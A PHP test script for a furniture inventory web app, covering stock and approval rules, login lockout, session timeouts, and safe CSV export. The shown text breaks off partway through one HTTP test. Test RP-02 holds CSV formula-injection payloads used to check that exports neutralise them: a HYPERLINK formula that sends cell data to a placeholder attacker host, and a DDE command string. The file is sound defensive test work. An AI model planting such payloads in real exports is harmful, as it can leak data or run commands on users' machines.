<?php
/**
 * Automated checks for the business rules (run from the command line, never on the live database).
 *
 *   php tests/run_tests.php                       service-level rule tests
 *   php tests/run_tests.php http://localhost/furniture-inventory/public/index.php
 *                                                 also run HTTP tests (roles, sessions, concurrency)
 *
 * WARNING: the tests reload database/schema.sql, which DROPS and recreates furniture_inventory.
 */
declare(strict_types=1);
require dirname(__DIR__) . '/app/core/bootstrap.php';

$pass = 0; $fail = 0;
function check(string $id, string $name, callable $fn): void
{
    global $pass, $fail;
    try { $fn(); $pass++; echo "PASS  $id  $name\n"; }
    catch (Throwable $t) { $fail++; echo "FAIL  $id  $name\n      " . $t->getMessage() . "\n"; }
}
function ok(bool $cond, string $msg = 'assertion failed'): void { if (!$cond) throw new RuntimeException($msg); }
function refuses(callable $fn, string $contains = ''): void
{
    try { $fn(); } catch (BusinessRuleException | PDOException $e) {
        if ($contains !== '' && stripos($e->getMessage(), $contains) === false) throw new RuntimeException('Refused with an unexpected message: ' . $e->getMessage());
        return;
    }
    throw new RuntimeException('Expected the operation to be refused, but it succeeded.');
}
function resetDb(): void
{
    $c = require APP_ROOT . '/config/config.php';
    $pdo = new PDO("mysql:host={$c['db_host']};port={$c['db_port']};charset=utf8mb4", $c['db_user'], $c['db_pass'],
        [PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION, PDO::MYSQL_ATTR_MULTI_STATEMENTS => true]);
    $pdo->exec(file_get_contents(APP_ROOT . '/database/schema.sql'));
    while ($pdo->query('SELECT 1')) break;
}
function qty(int $pid): array { return Database::one('SELECT current_quantity AS q, stock_revision AS r FROM furniture_products WHERE product_id=?', [$pid]); }
function movements(): int { return (int)Database::value('SELECT COUNT(*) FROM stock_movements'); }
function localNow(): string { return local_now_input(); }

const SAMIR = 7, TARIQ = 6, HUDA = 5, RANA = 3, KARIM = 2, LEILA = 1;
const OAK = 1, SOFA = 3, DESK = 6, CHAIR = 9, BOOKCASE = 8, RATTAN = 14;

resetDb();
echo "Service-level rule tests\n";

check('ST-01', 'Receipt increases the balance by exactly the quantity and advances the revision', function () {
    $b = qty(OAK); $m = movements();
    StockService::record(OAK, SAMIR, 'Incoming', '4', localNow(), 'Delivery note 90');
    $a = qty(OAK);
    ok($a['q'] == $b['q'] + 4 && $a['r'] == $b['r'] + 1 && movements() === $m + 1);
});
check('ST-02', 'Issue larger than the stock is refused and changes nothing', function () {
    $b = qty(SOFA); $m = movements();
    refuses(fn() => StockService::record(SOFA, SAMIR, 'Outgoing', '99', localNow(), 'Order 1'), 'cannot be issued');
    ok(qty(SOFA) == $b && movements() === $m);
});
check('ST-03', 'Zero, negative and decimal quantities are refused', function () {
    foreach (['0', '-3', '2.5', 'abc', ''] as $q) refuses(fn() => StockService::record(OAK, SAMIR, 'Incoming', $q, localNow(), 'x'));
});
check('ST-04', 'Missing reference and future dates are refused', function () {
    refuses(fn() => StockService::record(OAK, SAMIR, 'Incoming', '1', localNow(), '   '));
    refuses(fn() => StockService::record(OAK, SAMIR, 'Incoming', '1', '2099-01-01T10:00', 'x'), 'future');
});
check('ST-05', 'Archived products cannot receive stock', function () {
    refuses(fn() => StockService::record(13, SAMIR, 'Incoming', '1', localNow(), 'x'), 'active product');
});
check('LS-01', 'Low stock means strictly below minimum; equal is not low', function () {
    Database::run('UPDATE furniture_products SET minimum_stock_level = current_quantity WHERE product_id = ?', [BOOKCASE]);
    $ids = array_column(ProductModel::lowStock(), 'product_id');
    ok(!in_array(BOOKCASE, $ids) && in_array(CHAIR, $ids));
    Database::run('UPDATE furniture_products SET minimum_stock_level = 3 WHERE product_id = ?', [BOOKCASE]);
});
check('PC-01', 'Count submission records the difference but leaves stock unchanged', function () {
    $b = qty(DESK);
    $id = CountService::submit(DESK, SAMIR, '8', 'test');
    $c = Database::one('SELECT * FROM physical_counts WHERE count_id=?', [$id]);
    ok(qty(DESK) == $b && $c['recorded_quantity'] == $b['q'] && $c['recorded_stock_revision'] == $b['r'] && $c['status'] === 'Pending');
});
check('PC-02', 'Counted quantity of zero is accepted; negative is refused', function () {
    CountService::submit(RATTAN, SAMIR, '0', '');
    refuses(fn() => CountService::submit(DESK, SAMIR, '-1', ''));
});
check('PC-03', 'Approving a non-zero count posts exactly one linked Cycle Count Variance adjustment', function () {
    $id = (int)Database::value("SELECT count_id FROM physical_counts WHERE product_id=? AND status='Pending'", [DESK]);
    $b = qty(DESK); $m = movements();
    ok(CountService::decide($id, RANA, 'approve', 'Shelf checked') === 'Approved');
    $mv = Database::one('SELECT m.* FROM stock_movements m JOIN count_decisions d ON d.decision_id=m.decision_id WHERE d.count_id=?', [$id]);
    ok(movements() === $m + 1 && qty(DESK)['q'] == $b['q'] + 1 && $mv['quantity_change'] == 1 && str_contains($mv['reason_or_reference'], 'Cycle Count Variance'));
});
check('PC-04', 'Approving a zero-difference count records the decision but posts no movement', function () {
    $id = CountService::submit(BOOKCASE, SAMIR, (string)qty(BOOKCASE)['q'], '');
    $m = movements();
    ok(CountService::decide($id, RANA, 'approve', 'Matches') === 'Approved' && movements() === $m);
    ok((int)Database::value('SELECT COUNT(*) FROM count_decisions WHERE count_id=?', [$id]) === 1);
});
check('PC-05', 'A count outdated by a later movement requires a recount and creates no adjustment', function () {
    $id = CountService::submit(OAK, SAMIR, '1', '');
    StockService::record(OAK, HUDA, 'Incoming', '1', localNow(), 'Delivery note 91');
    $m = movements(); $b = qty(OAK);
    ok(CountService::decide($id, RANA, 'approve', 'x') === 'Requires recount');
    ok(movements() === $m && qty(OAK) == $b && !Database::value('SELECT 1 FROM count_decisions WHERE count_id=?', [$id]));
});
check('PC-06', 'Outdated even when later movements return the balance to the same quantity', function () {
    $id = CountService::submit(OAK, SAMIR, '3', '');
    StockService::record(OAK, HUDA, 'Incoming', '2', localNow(), 'in');
    StockService::record(OAK, HUDA, 'Outgoing', '2', localNow(), 'out');
    ok(CountService::decide($id, RANA, 'approve', 'x') === 'Requires recount');
});
check('PC-07', 'Rejecting a count leaves stock unchanged; a second decision is refused', function () {
    $id = CountService::submit(SOFA, SAMIR, '1', '');
    $b = qty(SOFA);
    ok(CountService::decide($id, RANA, 'reject', 'Recount needed') === 'Rejected' && qty(SOFA) == $b);
    refuses(fn() => CountService::decide($id, KARIM, 'approve', 'x'), 'already been decided');
});
check('PC-08', 'Only a Store Manager can decide, and a reason is required', function () {
    $id = CountService::submit(SOFA, SAMIR, '2', '');
    refuses(fn() => CountService::decide($id, HUDA, 'approve', 'x'), 'Store Manager');
    refuses(fn() => CountService::decide($id, LEILA, 'approve', 'x'), 'Store Manager');
    refuses(fn() => CountService::decide($id, SAMIR, 'approve', 'x'), 'submitted');
    refuses(fn() => CountService::decide($id, RANA, 'approve', '  '), 'reason');
});

$receipt = 0;
check('AR-01', 'A correction request is Pending and leaves stock unchanged', function () use (&$receipt) {
    $receipt = StockService::record(OAK, SAMIR, 'Incoming', '100', localNow(), 'Delivery note 82');
    $b = qty(OAK);
    $id = RequestService::submitCorrection(SAMIR, $receipt, '10', 'Data Entry Error', 'Note 82 says 10');
    $r = Database::one('SELECT * FROM adjustment_requests WHERE request_id=?', [$id]);
    ok($r['status'] === 'Pending' && (int)$r['proposed_quantity_change'] === -90 && qty(OAK) == $b);
});
check('AR-02', 'Only one open correction per movement; other users\' and adjustment movements cannot be corrected', function () use (&$receipt) {
    refuses(fn() => RequestService::submitCorrection(SAMIR, $receipt, '12', 'Data Entry Error', 'again'), 'already has');
    refuses(fn() => RequestService::submitCorrection(HUDA, $receipt, '12', 'Data Entry Error', 'not mine'), 'own');
    $adj = (int)Database::value("SELECT movement_id FROM stock_movements WHERE movement_type='Adjustment' LIMIT 1");
    refuses(fn() => RequestService::submitCorrection(SAMIR, $adj, '1', 'Data Entry Error', 'x'), 'own');
});
check('AR-03', 'Correction of an issue gives the right sign (issued 1, should be 2 => -1)', function () {
    $mid = StockService::record(SOFA, SAMIR, 'Outgoing', '1', localNow(), 'Order 200');
    $id = RequestService::submitCorrection(SAMIR, $mid, '2', 'Data Entry Error', 'Two left');
    ok((int)Database::value('SELECT proposed_quantity_change FROM adjustment_requests WHERE request_id=?', [$id]) === -1);
    RequestService::decide($id, RANA, 'reject', 'Cleanup');
});
check('AR-04', 'Write-off above the recorded balance, zero quantity or wrong reason is refused', function () {
    refuses(fn() => RequestService::submitWriteOff(SAMIR, CHAIR, '999', 'Damaged Goods', 'x'), 'cannot be written off');
    refuses(fn() => RequestService::submitWriteOff(SAMIR, CHAIR, '0', 'Damaged Goods', 'x'));
    refuses(fn() => RequestService::submitWriteOff(SAMIR, CHAIR, '1', 'Data Entry Error', 'x'));
    refuses(fn() => RequestService::submitWriteOff(SAMIR, CHAIR, '1', 'Lost Stock', ' '));
});
check('AR-05', 'Approval posts exactly one Adjustment linked to the request and the original movement', function () use (&$receipt) {
    $id = (int)Database::value('SELECT request_id FROM adjustment_requests WHERE original_movement_id=?', [$receipt]);
    $b = qty(OAK); $m = movements();
    ok(RequestService::decide($id, RANA, 'approve', 'Delivery note confirms 10') === 'Approved');
    $mv = Database::one('SELECT * FROM stock_movements WHERE adjustment_request_id=?', [$id]);
    ok(movements() === $m + 1 && qty(OAK)['q'] == $b['q'] - 90 && $mv['quantity_change'] == -90 && str_contains($mv['reason_or_reference'], "corrects #$receipt"));
    ok((int)Database::value('SELECT quantity_change FROM stock_movements WHERE movement_id=?', [$receipt]) === 100, 'original must stay unchanged');
});
check('AR-06', 'A repeated decision on the same request is refused without a second movement', function () use (&$receipt) {
    $id = (int)Database::value('SELECT request_id FROM adjustment_requests WHERE original_movement_id=?', [$receipt]);
    $m = movements();
    refuses(fn() => RequestService::decide($id, KARIM, 'approve', 'again'), 'already been decided');
    ok(movements() === $m);
});
check('AR-07', 'Rejection records the reason and leaves stock unchanged', function () {
    $id = RequestService::submitWriteOff(SAMIR, DESK, '1', 'Lost Stock', 'Missing');
    $b = qty(DESK);
    ok(RequestService::decide($id, RANA, 'reject', 'Found in storage') === 'Rejected' && qty(DESK) == $b);
    ok(Database::value('SELECT decision_reason FROM adjustment_requests WHERE request_id=?', [$id]) === 'Found in storage');
});
check('AR-08', 'A request outdated by a later movement becomes Stale with no movement', function () {
    $id = RequestService::submitWriteOff(SAMIR, CHAIR, '1', 'Damaged Goods', 'Cracked seat');
    StockService::record(CHAIR, HUDA, 'Incoming', '3', localNow(), 'Delivery note 92');
    $m = movements(); $b = qty(CHAIR);
    ok(RequestService::decide($id, RANA, 'approve', 'ok') === 'Stale' && movements() === $m && qty(CHAIR) == $b);
});
check('AR-09', 'A Clerk or Administrator cannot decide a request', function () {
    $id = RequestService::submitWriteOff(SAMIR, CHAIR, '1', 'Damaged Goods', 'Scratched');
    refuses(fn() => RequestService::decide($id, HUDA, 'approve', 'x'), 'Store Manager');
    refuses(fn() => RequestService::decide($id, LEILA, 'approve', 'x'), 'Store Manager');
    refuses(fn() => RequestService::decide($id, SAMIR, 'approve', 'x'), 'own request');
});
check('DB-01', 'Database unique key blocks a second movement for the same request', function () {
    $req = (int)Database::value("SELECT adjustment_request_id FROM stock_movements WHERE adjustment_request_id IS NOT NULL LIMIT 1");
    refuses(fn() => Database::run("INSERT INTO stock_movements (product_id, recorded_by_user_id, adjustment_request_id, movement_type, quantity_change, transaction_date, recorded_at, reason_or_reference) VALUES (1,3,?,'Adjustment',-1,NOW(),NOW(),'dup')", [$req]));
});
check('DB-02', 'Database CHECK constraints reject a wrong-signed or unlinked movement', function () {
    refuses(fn() => Database::run("INSERT INTO stock_movements (product_id, recorded_by_user_id, movement_type, quantity_change, transaction_date, recorded_at, reason_or_reference) VALUES (1,7,'Incoming',-5,NOW(),NOW(),'bad')"));
    refuses(fn() => Database::run("INSERT INTO stock_movements (product_id, recorded_by_user_id, movement_type, quantity_change, transaction_date, recorded_at, reason_or_reference) VALUES (1,7,'Adjustment',5,NOW(),NOW(),'no source')"));
    refuses(fn() => Database::run("UPDATE furniture_products SET current_quantity = -1 WHERE product_id = 1"));
});
check('PM-01', 'Duplicate product codes and invalid prices are refused; new products start at zero', function () {
    refuses(fn() => ProductModel::create(['code' => 'fur-101', 'name' => 'x', 'category' => '1', 'price' => '1', 'minimum' => '1'], RANA), 'already used');
    refuses(fn() => ProductModel::create(['code' => 'X-1', 'name' => 'x', 'category' => '1', 'price' => '-1', 'minimum' => '1'], RANA));
    $id = ProductModel::create(['code' => 'X-2', 'name' => 'Test stool', 'category' => '1', 'price' => '12.50', 'minimum' => '1'], RANA);
    ok(qty($id) == ['q' => 0, 'r' => 0]);
});
check('PM-02', 'A product with history cannot be deleted; an unused one can', function () {
    refuses(fn() => ProductModel::delete(OAK, RANA), 'archived');
    $id = (int)Database::value("SELECT product_id FROM furniture_products WHERE product_code='X-2'");
    ProductModel::delete($id, RANA);
    ok(!ProductModel::find($id));
});
check('PM-03', 'A category used by an archived product cannot be deleted; an unused one can', function () {
    refuses(fn() => ProductModel::deleteCategory(2, RANA), 'used');
    ProductModel::deleteCategory(5, RANA);
});
check('UA-01', 'Accounts with history cannot be deleted; Administrator cannot deactivate self', function () {
    refuses(fn() => UserModel::delete(SAMIR, LEILA));
    refuses(fn() => UserModel::save(LEILA, ['full_name' => 'Leila Mansour', 'email' => 'leila@furnitureco.example', 'role_id' => 1, 'account_status' => 'Inactive'], LEILA), 'own');
});
check('RP-01', 'Movement report includes archived products and the export uses the same filtered rows', function () {
    $all = ReportService::movements([]);
    ok((bool)array_filter($all, fn($r) => $r['product_status'] === 'Archived'));
    $adj = ReportService::movements(['type' => 'Adjustment']);
    ok(count($adj) === (int)Database::value("SELECT COUNT(*) FROM stock_movements WHERE movement_type='Adjustment'"));
});

/** Run a CSV export in this process and return its cells, parsed as a spreadsheet would (cells may hold line breaks). */
function exportCsvCells(string $report, array $f = []): array
{
    $csv = ReportService::csvText($report, $f, ['full_name' => 'Rana Haddad', 'role_name' => 'Store Manager']);
    $h = fopen('php://memory', 'w+'); fwrite($h, $csv); rewind($h);
    $rows = [];
    while (($r = fgetcsv($h, null, ',', '"', '')) !== false) $rows[] = array_map('strval', $r);
    fclose($h);
    return $rows;
}
check('RP-02', 'DEF-07: product names and references starting with each OWASP formula character are exported as text', function () {
    $names = []; $refs = [];
    foreach (ReportService::CSV_FORMULA_STARTS as $i => $c) {
        $id = ProductModel::create(['code' => "INJ-$i", 'name' => "Injection test $i", 'category' => '1', 'price' => '1', 'minimum' => '0'], RANA);
        StockService::record($id, SAMIR, 'Incoming', '2', localNow(), "Delivery $i");
        StockService::record($id, SAMIR, 'Outgoing', '1', localNow(), "Order $i");
        // Written straight to the database: the forms trim leading tabs and line breaks, so this is the worst case.
        $name = $c . 'HYPERLINK("http://evil.example/?x="&A1,"Click")';
        $ref = $c . 'cmd|\' /C calc\'!A0';
        Database::run('UPDATE furniture_products SET product_name = ? WHERE product_id = ?', [$name, $id]);
        Database::run("UPDATE stock_movements SET reason_or_reference = ? WHERE product_id = ? AND movement_type = 'Incoming'", [$ref, $id]);
        $names[$id] = $name; $refs[$id] = $ref;
    }
    $cells = array_merge(...exportCsvCells('current'), ...exportCsvCells('movements'));
    foreach ($names + $refs as $v) {
        ok(in_array("'" . $v, $cells, true), 'not neutralised: ' . json_encode($v));
        ok(!in_array($v, $cells, true), 'exported unchanged: ' . json_encode($v));
    }
    foreach ($cells as $v) {
        if (preg_match('/^[+-]?\d+(\.\d+)?$/', $v)) continue;
        foreach (ReportService::CSV_FORMULA_STARTS as $c) ok(!str_starts_with($v, $c), 'cell starts with a formula character: ' . json_encode($v));
    }
});
check('RP-03', 'DEF-07: negative and positive stock changes stay plain numbers; every cell is quoted so separators cannot start a new cell', function () {
    $rows = exportCsvCells('movements', ['type' => 'Outgoing']);
    $changes = array_column(array_slice($rows, 7), 4);
    ok($changes && !array_filter($changes, fn($v) => !preg_match('/^-\d+$/', $v)), 'Outgoing changes should be -N: ' . implode(',', $changes));
    $in = array_column(array_slice(exportCsvCells('movements', ['type' => 'Incoming']), 7), 4);
    ok($in && !array_filter($in, fn($v) => !preg_match('/^\+\d+$/', $v)), 'Incoming changes should be +N');
    ok(ReportService::csvSafe('-3') === '-3' && ReportService::csvSafe('+4') === '+4' && ReportService::csvSafe('-2.5') === '-2.5');
    ok(ReportService::csvSafe('-2+3+cmd|x') === "'-2+3+cmd|x" && ReportService::csvSafe('Oak table') === 'Oak table');
    ok(ReportService::csvLine(['Chair;=1+1', 'Say "hi"', '=SUM(A1)', '']) === "\"Chair;=1+1\",\"Say \"\"hi\"\"\",\"'=SUM(A1)\",\"\"\n");
});

check('SEC-01', 'DEF-02: four free wrong passwords, then locks of 1, 2, 4, 8 and at most 15 minutes', function () {
    $got = array_map(fn($n) => LoginThrottle::lockMinutes($n), range(1, 12));
    ok($got === [0, 0, 0, 0, 1, 2, 4, 8, 15, 15, 15, 15], 'schedule ' . implode(',', $got));
});
check('SEC-02', 'DEF-02: the fifth wrong password in a row locks the account and writes an administrator alert', function () {
    for ($i = 1; $i <= 4; $i++) ok(Auth::attempt('huda@furnitureco.example', 'wrong' . $i) === 'The email or password is not correct.');
    ok(!LoginThrottle::remainingSeconds(UserModel::find(HUDA)), 'locked too early');
    ok(str_contains(Auth::attempt('huda@furnitureco.example', 'wrong5'), 'locked for 1 more minute'));
    $u = UserModel::find(HUDA);
    ok((int)$u['failed_sign_ins'] === 5 && LoginThrottle::remainingSeconds($u) > 0);
    $alert = Database::one("SELECT * FROM audit_records WHERE action=? AND entity_id=? ORDER BY audit_id DESC LIMIT 1", [LoginThrottle::ALERT_ACTION, HUDA]);
    ok($alert && $alert['entity_type'] === 'signin' && str_contains($alert['details'], '5 wrong passwords'));
    ok(in_array(HUDA, array_map('intval', array_column(LoginThrottle::recentAlerts(), 'user_id'))), 'alert not listed for the Administrator');
});
check('SEC-03', 'DEF-02: while locked even the right password is refused and does not lengthen the lock; after expiry it works and resets', function () {
    $before = UserModel::find(HUDA);
    ok(str_contains(Auth::attempt('huda@furnitureco.example', 'Clerk123!'), 'locked'));
    $after = UserModel::find(HUDA);
    ok($after['failed_sign_ins'] === $before['failed_sign_ins'] && $after['sign_in_locked_until'] === $before['sign_in_locked_until']);
    Database::run('UPDATE users SET sign_in_locked_until = ? WHERE user_id = ?', [gmdate('Y-m-d H:i:s', time() - 1), HUDA]);
    ok(str_contains(Auth::attempt('huda@furnitureco.example', 'wrong6'), 'locked for 2 more minutes'), 'second lock should be 2 minutes');
    Database::run('UPDATE users SET sign_in_locked_until = ? WHERE user_id = ?', [gmdate('Y-m-d H:i:s', time() - 1), HUDA]);
    ok(Auth::attempt('huda@furnitureco.example', 'Clerk123!') === '');
    $u = UserModel::find(HUDA);
    ok((int)$u['failed_sign_ins'] === 0 && $u['sign_in_locked_until'] === null);
    $_SESSION = [];
});
check('SEC-04', 'DEF-02: an Administrator can clear a lock early, and it is audited; locks never last past 15 minutes', function () {
    for ($i = 0; $i < 9; $i++) LoginThrottle::recordFailure(TARIQ);
    $left = LoginThrottle::remainingSeconds(UserModel::find(TARIQ));
    ok($left > 0 && $left <= 15 * 60, "lock $left s");
    LoginThrottle::unlock(TARIQ, LEILA);
    ok(LoginThrottle::remainingSeconds(UserModel::find(TARIQ)) === 0);
    ok((bool)Database::value("SELECT 1 FROM audit_records WHERE action='Clear sign-in lock' AND user_id=? AND entity_id=?", [LEILA, TARIQ]));
});
check('SC-01', 'An older database without the sign-in lock columns is upgraded automatically at sign-in, keeping its data', function () {
    $users = (int)Database::value('SELECT COUNT(*) FROM users');
    Database::pdo()->exec('ALTER TABLE users DROP COLUMN sign_in_locked_until, DROP COLUMN failed_sign_ins');
    $r = new ReflectionProperty(Schema::class, 'checked'); $r->setValue(null, false);
    ok(Auth::attempt('rana@furnitureco.example', 'wrong') === 'The email or password is not correct.');
    ok((bool)Database::value("SHOW COLUMNS FROM users LIKE 'sign_in_locked_until'"), 'columns not added');
    ok((int)Database::value('SELECT failed_sign_ins FROM users WHERE user_id = ?', [RANA]) === 1);
    ok((int)Database::value('SELECT COUNT(*) FROM users') === $users);
    LoginThrottle::reset(RANA); $_SESSION = [];
});
check('TO-01', 'DEF-03: idle check signs out only after more than the limit, and sessions with no activity time', function () {
    $t = 1_800_000_000;
    ok(!Auth::idleExpired($t - 30 * 60, $t, 30) && Auth::idleExpired($t - 30 * 60 - 1, $t, 30));
    ok(!Auth::idleExpired($t - 10, $t, 5) && Auth::idleExpired(null, $t, 30));
});
check('TO-02', 'DEF-03: idle limit defaults to 30 minutes and ignores an invalid stored value', function () {
    ok(Settings::idleTimeoutMinutes() === 30);
    Settings::set('idle_timeout_minutes', 'abc', LEILA); ok(Settings::idleTimeoutMinutes() === 30);
    Settings::set('idle_timeout_minutes', '45', LEILA); ok(Settings::idleTimeoutMinutes() === 45);
    Settings::set('idle_timeout_minutes', '30', LEILA);
});

check('OV-01', 'F02/F08: the overdue list shows only pending items older than the setting, oldest first', function () {
    Database::run("UPDATE adjustment_requests SET submitted_at = UTC_TIMESTAMP() WHERE status = 'Pending'");
    Database::run("UPDATE physical_counts SET submitted_at = UTC_TIMESTAMP() WHERE status = 'Pending'");
    ok(ReviewQueue::overdue() === [], 'new items must not be overdue');
    $w = RequestService::submitWriteOff(SAMIR, OAK, '1', 'Damaged Goods', 'Overdue test');
    StockService::record(OAK, SAMIR, 'Incoming', '3', localNow(), 'Overdue test');
    $m = (int)Database::value('SELECT MAX(movement_id) FROM stock_movements');
    $r = RequestService::submitCorrection(SAMIR, $m, '2', 'Data Entry Error', 'Overdue test');
    $c = CountService::submit(OAK, SAMIR, '1', 'Overdue test');
    $age = fn(string $table, string $key, int $id, int $hours) => Database::run("UPDATE $table SET submitted_at = ? WHERE $key = ?", [gmdate('Y-m-d H:i:s', time() - $hours * 3600), $id]);
    $age('adjustment_requests', 'request_id', $w, 47); // just under 2 days
    $age('adjustment_requests', 'request_id', $r, 49); // just over 2 days
    $age('physical_counts', 'count_id', $c, 100);
    $list = fn() => array_map(fn($x) => $x['kind'] . $x['id'], ReviewQueue::overdue());
    ok($list() === ["Count$c", "Correction$r"], 'limit 2 days: ' . implode(', ', $list()));
    Settings::set('review_age_days', '4', LEILA); ok($list() === ["Count$c"], 'limit 4 days: ' . implode(', ', $list()));
    Settings::set('review_age_days', '1', LEILA); ok($list() === ["Count$c", "Correction$r", "Write-off$w"], 'limit 1 day: ' . implode(', ', $list()));
    Settings::set('review_age_days', '2', LEILA);
});
check('OV-02', 'F02/F08: reading the list changes no status or stock; a decided item leaves the list', function () {
    $b = qty(OAK); $m = movements(); $before = ReviewQueue::overdue();
    ok(count($before) === 2 && ReviewQueue::overdue() === $before && qty(OAK) == $b && movements() === $m);
    $id = (int)$before[0]['id'];
    ok(Database::value('SELECT status FROM physical_counts WHERE count_id = ?', [$id]) === 'Pending');
    CountService::decide($id, RANA, 'reject', 'Checked again');
    ok(count(ReviewQueue::overdue()) === 1 && ReviewQueue::overdue()[0]['kind'] === 'Correction');
});

// ---------------------------------------------------------------------------
$base = $argv[1] ?? '';
if ($base !== '') {
    echo "\nHTTP tests against $base\n";
    resetDb();
    $session = function () use ($base) {
        $jar = tempnam(sys_get_temp_dir(), 'fis');
        return new class($base, $jar) {
            public function __construct(public string $base, public string $jar) {}
            public function req(string $page, ?array $post = null, array $q = []): array {
                $ch = curl_init($this->base . '?' . http_build_query(['page' => $page] + $q));
                curl_setopt_array($ch, [CURLOPT_RETURNTRANSFER => true, CURLOPT_COOKIEJAR => $this->jar, CURLOPT_COOKIEFILE => $this->jar, CURLOPT_FOLLOWLOCATION => true]);
                if ($post !== null) { curl_setopt($ch, CURLOPT_POST, true); curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query($post)); }
                $body = curl_exec($ch); $code = curl_getinfo($ch, CURLINFO_RESPONSE_CODE); curl_close($ch);
                return [$code, (string)$body];
            }
            public function csrf(string $page = 'dashboard'): string { [, $b] = $this->req($page); preg_match('/name="csrf" value="([^"]+)"/', $b, $m); return $m[1] ?? ''; }
            public function login(string $email, string $pw): string { $t = $this->csrf('signin'); [, $b] = $this->req('signin', ['csrf' => $t, 'email' => $email, 'password' => $pw]); return $b; }
        };
    };
    check('HT-01', 'Protected pages redirect to sign-in without a session', function () use ($session) {
        $s = $session(); [, $b] = $s->req('reports'); ok(str_contains($b, 'Sign in'));
    });
    check('HT-02', 'Wrong password and inactive accounts are refused', function () use ($session) {
        ok(str_contains($session()->login('samir@furnitureco.example', 'nope'), 'not correct'));
        ok(str_contains($session()->login('omar@furnitureco.example', 'Clerk123!'), 'inactive'));
    });
    check('HT-03', 'A Manager posting a receipt directly is denied (403) and no movement is created', function () use ($session) {
        $s = $session(); $s->login('rana@furnitureco.example', 'Manager123!');
        $m = movements(); $t = $s->csrf();
        [$code] = $s->req('receive', ['csrf' => $t, 'product_id' => 1, 'quantity' => 5, 'date' => local_now_input(), 'reference' => 'x']);
        ok($code === 403 && movements() === $m);
        ok((bool)Database::value("SELECT 1 FROM audit_records WHERE user_id=3 AND outcome='Denied' AND entity_type='movement'"));
    });
    check('HT-04', 'Clerk and Administrator cannot export reports', function () use ($session) {
        $s = $session(); $s->login('samir@furnitureco.example', 'Clerk123!'); [$c1] = $s->req('reports', null, ['export' => 'csv']);
        $a = $session(); $a->login('leila@furnitureco.example', 'Admin123!'); [$c2] = $a->req('report_movements', null, ['export' => 'pdf']);
        ok($c1 === 403 && $c2 === 403);
    });
    check('HT-05', 'A form without the CSRF token is refused', function () use ($session) {
        $s = $session(); $s->login('samir@furnitureco.example', 'Clerk123!'); $m = movements();
        [$code] = $s->req('receive', ['product_id' => 1, 'quantity' => 5, 'date' => local_now_input(), 'reference' => 'x']);
        ok($code === 400 && movements() === $m);
    });
    check('HT-06', 'Deactivating an account ends its open session on the next request', function () use ($session) {
        $s = $session(); $s->login('huda@furnitureco.example', 'Clerk123!');
        [, $b] = $s->req('dashboard'); ok(str_contains($b, 'Clerk workspace'));
        Database::run("UPDATE users SET account_status='Inactive' WHERE user_id=5");
        [, $b] = $s->req('receive'); ok(str_contains($b, 'Sign in'));
        Database::run("UPDATE users SET account_status='Active' WHERE user_id=5");
    });
    check('HT-07', 'CSV export contains every matching row plus filter, user and time headers', function () use ($session) {
        $s = $session(); $s->login('rana@furnitureco.example', 'Manager123!');
        [, $csv] = $s->req('report_movements', null, ['export' => 'csv', 'type' => 'Outgoing']);
        $n = (int)Database::value("SELECT COUNT(*) FROM stock_movements WHERE movement_type='Outgoing'");
        ok(str_contains($csv, 'Filters: type Outgoing') && str_contains($csv, 'Generated by: Rana Haddad') && str_contains($csv, "Rows: $n"));
        ok(substr_count(trim($csv), "\n") === 6 + $n, 'row count mismatch');
        [, $pdf] = $s->req('reports', null, ['export' => 'pdf']); ok(str_starts_with($pdf, '%PDF-'));
    });
    check('HT-08', 'Two Managers approving the same request at the same moment create one movement', function () use ($session) {
        $wid = RequestService::submitWriteOff(SAMIR, 2, '1', 'Damaged Goods', 'Chipped top');
        $a = $session(); $a->login('rana@furnitureco.example', 'Manager123!'); $ta = $a->csrf();
        $b = $session(); $b->login('karim@furnitureco.example', 'Manager123!'); $tb = $b->csrf();
        $mh = curl_multi_init(); $hs = [];
        foreach ([[$a, $ta], [$b, $tb]] as [$s, $t]) {
            $ch = curl_init($s->base . '?page=requests_review');
            curl_setopt_array($ch, [CURLOPT_RETURNTRANSFER => true, CURLOPT_COOKIEFILE => $s->jar, CURLOPT_POST => true,
                CURLOPT_POSTFIELDS => http_build_query(['csrf' => $t, 'id' => $wid, 'decision' => 'approve', 'reason' => 'Checked'])]);
            curl_multi_add_handle($mh, $ch); $hs[] = $ch;
        }
        do { curl_multi_exec($mh, $running); curl_multi_select($mh); } while ($running);
        ok((int)Database::value('SELECT COUNT(*) FROM stock_movements WHERE adjustment_request_id=?', [$wid]) === 1);
        ok(qty(2)['q'] == 5, 'balance should drop by exactly 1');
    });
    check('HT-09', 'Simultaneous issues that together exceed stock never make the balance negative', function () use ($session) {
        // Bookcase holds 4. Six parallel issues of 1 each: exactly 4 may succeed.
        $mh = curl_multi_init(); $hs = [];
        for ($i = 0; $i < 6; $i++) {
            $s = $session(); $s->login(['samir', 'huda', 'tariq'][$i % 3] . '@furnitureco.example', 'Clerk123!'); $t = $s->csrf('issue');
            $ch = curl_init($s->base . '?page=issue');
            curl_setopt_array($ch, [CURLOPT_RETURNTRANSFER => true, CURLOPT_COOKIEFILE => $s->jar, CURLOPT_POST => true,
                CURLOPT_POSTFIELDS => http_build_query(['csrf' => $t, 'product_id' => BOOKCASE, 'quantity' => 1, 'date' => local_now_input(), 'reference' => "Race $i"])]);
            curl_multi_add_handle($mh, $ch);
        }
        do { curl_multi_exec($mh, $running); curl_multi_select($mh); } while ($running);
        $issued = (int)Database::value("SELECT COUNT(*) FROM stock_movements WHERE product_id=? AND reason_or_reference LIKE 'Race %'", [BOOKCASE]);
        ok(qty(BOOKCASE)['q'] == 0 && $issued === 4, "issued $issued, balance " . qty(BOOKCASE)['q']);
    });
    check('HT-10', 'DEF-02: repeated wrong passwords lock the account over HTTP, the Administrator sees the alert and can clear it', function () use ($session) {
        $s = $session();
        for ($i = 1; $i <= 4; $i++) ok(str_contains($s->login('tariq@furnitureco.example', "bad$i"), 'not correct'));
        ok(str_contains($s->login('tariq@furnitureco.example', 'bad5'), 'locked for 1 more minute'));
        $b = $s->login('tariq@furnitureco.example', 'Clerk123!');
        ok(str_contains($b, 'locked') && !str_contains($b, 'Clerk workspace'), 'right password must be refused while locked');
        $a = $session(); $a->login('leila@furnitureco.example', 'Admin123!');
        [, $d] = $a->req('dashboard'); ok(str_contains($d, 'Security alert') && str_contains($d, 'tariq@furnitureco.example'), 'no alert on Admin dashboard');
